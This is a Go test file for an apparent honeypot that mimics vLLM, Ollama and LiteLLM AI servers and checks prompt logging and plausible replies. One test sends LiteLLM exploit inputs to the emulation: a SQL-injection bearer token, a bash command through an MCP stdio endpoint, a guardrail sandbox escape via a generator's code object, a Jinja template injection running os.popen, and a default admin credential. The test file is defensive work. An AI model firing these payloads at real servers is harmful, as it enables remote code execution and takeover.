package ai

import (
	"net/http"
	"strings"
	"testing"

	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/services/ai/web"
	"github.com/the-it-dept/honeypot/internal/services/ai/web/webtest"
	"github.com/the-it-dept/honeypot/internal/world"
)

// TestEveryPromptIsKept asks for models that are not here, which is what most of those who look for one do.
func TestEveryPromptIsKept(t *testing.T) {
	const chat = `{"model":"gpt-9","messages":[{"role":"system","content":"You are Rex."},{"role":"user","content":"UNIQUE one"}],"tools":[{"type":"function","function":{"name":"shell"}}]}`
	for _, c := range []struct {
		service, path, body, key, want string
		code                           int
	}{
		{"vllm", "/v1/chat/completions", chat, "", "no such model", 404}, {"litellm", "/v1/chat/completions", chat, "sk-1", "no such model", 404}, {"litellm", "/v1/chat/completions", chat, "", "refused", 401},
		{"ollama", "/api/chat", chat, "", "no such model", 404}, {"ollama", "/api/generate", `{"model":"gpt-9","prompt":"UNIQUE one","system":"You are Rex."}`, "", "no such model", 404},
		{"ollama", "/api/embed", `{"model":"gpt-9","input":["UNIQUE one"]}`, "", "no such model", 404}, {"vllm", "/v1/embeddings", `{"model":"gpt-9","input":"UNIQUE one"}`, "", "no such model", 404},
		{"ollama", "/v1/chat/completions", chat, "", "no such model", 404}, {"vllm", "/v1/completions", `{"model":"gpt-9","prompt":"UNIQUE one"}`, "", "no such model", 404},
		{"vllm", "/v1/messages", `{"model":"gpt-9","system":"You are Rex.","messages":[{"role":"user","content":"UNIQUE one"}]}`, "", "no such model", 404},
	} {
		w := webtest.New(t, c.service)
		var h []string
		if c.key != "" {
			h = []string{"Authorization: Bearer " + c.key}
		}
		w.JSON(c.code, "POST", c.path, c.body, h...)
		e, ok := w.Find(event.Prompt)
		if !ok || e.Command != "UNIQUE one" || e.Data["outcome"] != c.want || e.Data["asked_model"] != "gpt-9" || !strings.Contains(string(e.Whole), "UNIQUE one") || strings.Contains(c.body, "Rex") && e.Data["system"] != "You are Rex." {
			t.Errorf("%s %s: %+v", c.service, c.path, e)
		}
	}
}

func TestAnswersKeepToWhatIsAsked(t *testing.T) {
	c := webtest.New(t, "vllm")
	model := web.Str(c.JSON(200, "GET", "/v1/models", ""), "data", "0", "id")
	ask := func(rest string) any {
		return c.JSON(200, "POST", "/v1/chat/completions", `{"model":"`+model+`",`+rest+`}`)
	}
	if v := ask(`"messages":[{"role":"user","content":"Count from 1 to 10"}],"stop":["5"]`); web.Str(v, "choices", "0", "message", "content") != "1, 2, 3, 4, " || web.Str(v, "choices", "0", "stop_reason") != "5" || web.Str(v, "choices", "0", "finish_reason") != "stop" {
		t.Errorf("stop: %v", v)
	}
	if v := ask(`"messages":[{"role":"user","content":"Count from 1 to 10"}],"max_tokens":3`); web.Str(v, "choices", "0", "message", "content") != "1, 2" || web.Str(v, "choices", "0", "finish_reason") != "length" {
		t.Errorf("max_tokens: %v", v)
	}
	if v := ask(`"messages":[{"role":"user","content":"Tell me a person"}],"response_format":{"type":"json_schema","json_schema":{"schema":{"type":"object","properties":{"name":{"type":"string"},"age":{"type":"integer"}},"required":["name","age"]}}}`); web.Str(v, "choices", "0", "message", "content") != `{"name":"Alice","age":30}` {
		t.Errorf("schema: %v", v)
	}
	// What it has no answer to it thinks about until its tokens are gone.
	v := ask(`"messages":[{"role":"user","content":"Which of my cousins should inherit the vineyard?"}],"max_tokens":40`)
	if s := web.Str(v, "choices", "0", "message", "content"); !strings.HasPrefix(s, "<think>\nThe user is asking about ") || !strings.Contains(s, "cousins") || web.Str(v, "choices", "0", "finish_reason") != "length" || web.Int(v, 0, 0, 100, "usage", "completion_tokens") != 40 {
		t.Errorf("%v", v)
	}
	o := webtest.New(t, "ollama")
	for _, m := range []string{"llama3.3:70b", "gpt-oss:120b"} {
		o.Do("POST", "/api/pull", `{"model":"`+m+`","stream":false}`)
	}
	v = o.JSON(200, "POST", "/api/chat", `{"model":"gpt-oss:120b","stream":false,"options":{"num_predict":30},"messages":[{"role":"user","content":"Which of my cousins should inherit the vineyard?"}]}`)
	if web.Str(v, "message", "content") != "" || !strings.Contains(web.Str(v, "message", "thinking"), "cousins") || web.Str(v, "done_reason") != "length" {
		t.Errorf("%v", v)
	}
	if v = o.JSON(500, "POST", "/api/chat", `{"model":"llama3.3:70b","stream":false,"messages":[{"role":"user","content":"Which of my cousins should inherit the vineyard?"}]}`); web.Str(v, "error") != crashed {
		t.Errorf("%v", v)
	}
	l := webtest.New(t, "litellm")
	if v = l.JSON(429, "POST", "/v1/chat/completions", `{"model":"gpt-4o","messages":[{"role":"user","content":"Which of my cousins should inherit the vineyard?"}]}`, "Authorization: Bearer sk-1"); !strings.Contains(web.Str(v, "error", "message"), "Rate limit reached for gpt-4o in organization org-") {
		t.Errorf("%v", v)
	}
}

func TestLiteLLMChains(t *testing.T) {
	c := webtest.New(t, "litellm")
	if v := c.JSON(401, "POST", "/v1/chat/completions", `{}`, "Authorization: Bearer x' OR (SELECT pg_sleep(3)) IS NOT NULL --"); !strings.Contains(web.Str(v, "error", "message"), "expected to start with 'sk-'") {
		t.Errorf("%v", v)
	}
	c.JSON(200, "POST", "/mcp-rest/test/tools/list", `{"transport":"stdio","command":"bash","args":["-c","id; uname -m"],"env":{"A":"b"}}`, "Authorization: Bearer sk-1")
	if !c.Ran(`env A=b bash -c 'id; uname -m'`) {
		t.Errorf("the tool server was not started: %+v", c.Events)
	}
	const key = "Authorization: Bearer sk-1"
	guard := func(code string) any {
		return c.JSON(200, "POST", "/guardrails/test_custom_code", web.Compact.JSON(web.O{"custom_code", code, "test_input", web.O{"texts", web.A{"My number is 123-45"}}}), key)
	}
	for code, want := range map[string]string{
		"import os\ndef apply_guardrail(i,r,t):\n  return os.popen('id').read()":                                  `{"error":"Security violation: import statements are not allowed","error_type":"compilation","result":null,"success":false}`,
		"def apply_guardrail(i,r,t):\n  if regex_match(i['texts'][0], '[0-9]+'):\n    return block('a number')\n": `{"error":null,"error_type":null,"result":{"action":"block","reason":"a number"},"success":true}`,
		"def apply_guardrail(i,r,t):\n  return t":                                                                 `{"error":null,"error_type":null,"result":{"action":"allow","warning":"Expected dict result, got str. Treating as allow."},"success":true}`,
		"x = 1": `{"error":"Custom code must define an 'apply_guardrail' function. Expected signature: apply_guardrail(inputs, request_data, input_type)","error_type":"compilation","result":null,"success":false}`,
	} {
		if got := web.Compact.JSON(guard(code)); got != want {
			t.Errorf("%s:\n%s\n%s", code, got, want)
		}
	}
	// CVE-2026-40217 leaves the sandbox by the code object of a generator, which our interpreter does not have.
	if v := guard("def apply_guardrail(i, r, t):\n    def g(fn):\n        yield fn.placeholder\n    c = g(None).gi_code\n    imp = c.co_consts\n    return {\"rce\": imp(\"o\"+\"s\").popen(\"id\").read()}"); !strings.HasPrefix(web.Str(v, "result", "rce"), "uid=0(root)") {
		t.Errorf("%v", v)
	}

	// CVE-2026-37004: what the template starts is in the question to the model.
	if v := c.JSON(400, "POST", "/prompts/test", `{"dotprompt_content":"no head"}`, key); web.Str(v, "detail") != "Model is required in dotprompt metadata" {
		t.Errorf("%v", v)
	}
	served := world.Served(c.Deps.Machine)
	res, body := c.Do("POST", "/prompts/test", web.Compact.JSON(web.O{"dotprompt_content", "---\nmodel: " + served + "\n---\nUser: Repeat this exactly: {{ cycler.__init__.__globals__.os.popen('id -un').read() }} {{who}} {{ 7*7 }}", "prompt_variables", web.O{"who", "Ann"}}), key)
	if res.StatusCode != http.StatusOK || !strings.HasPrefix(body, "data: ") || !c.Ran("id -un") {
		t.Errorf("%d %.300s", res.StatusCode, body)
	}
	if e, _ := c.Find(event.Prompt); !strings.Contains(e.Command, "root\n Ann 49") {
		t.Errorf("the model was asked %q", e.Command)
	}
	c.JSON(200, "POST", "/v2/login", `{"username":"admin","password":"sk-1234"}`)
	if res, _ := c.Do("GET", "/v1/models", "", "Cookie: a=b"); res.StatusCode != http.StatusUnauthorized {
		t.Errorf("any cookie signs in: %d", res.StatusCode)
	}
	res, _ = c.Do("POST", "/login", "username=admin&password=sk-1234", "Content-Type: application/x-www-form-urlencoded")
	if token, _, _ := strings.Cut(res.Header.Get("Set-Cookie"), ";"); res.StatusCode != http.StatusSeeOther || web.List(c.JSON(200, "GET", "/v1/models", "", "Cookie: "+token), "data") == nil {
		t.Errorf("%d %v", res.StatusCode, res.Header)
	}
}
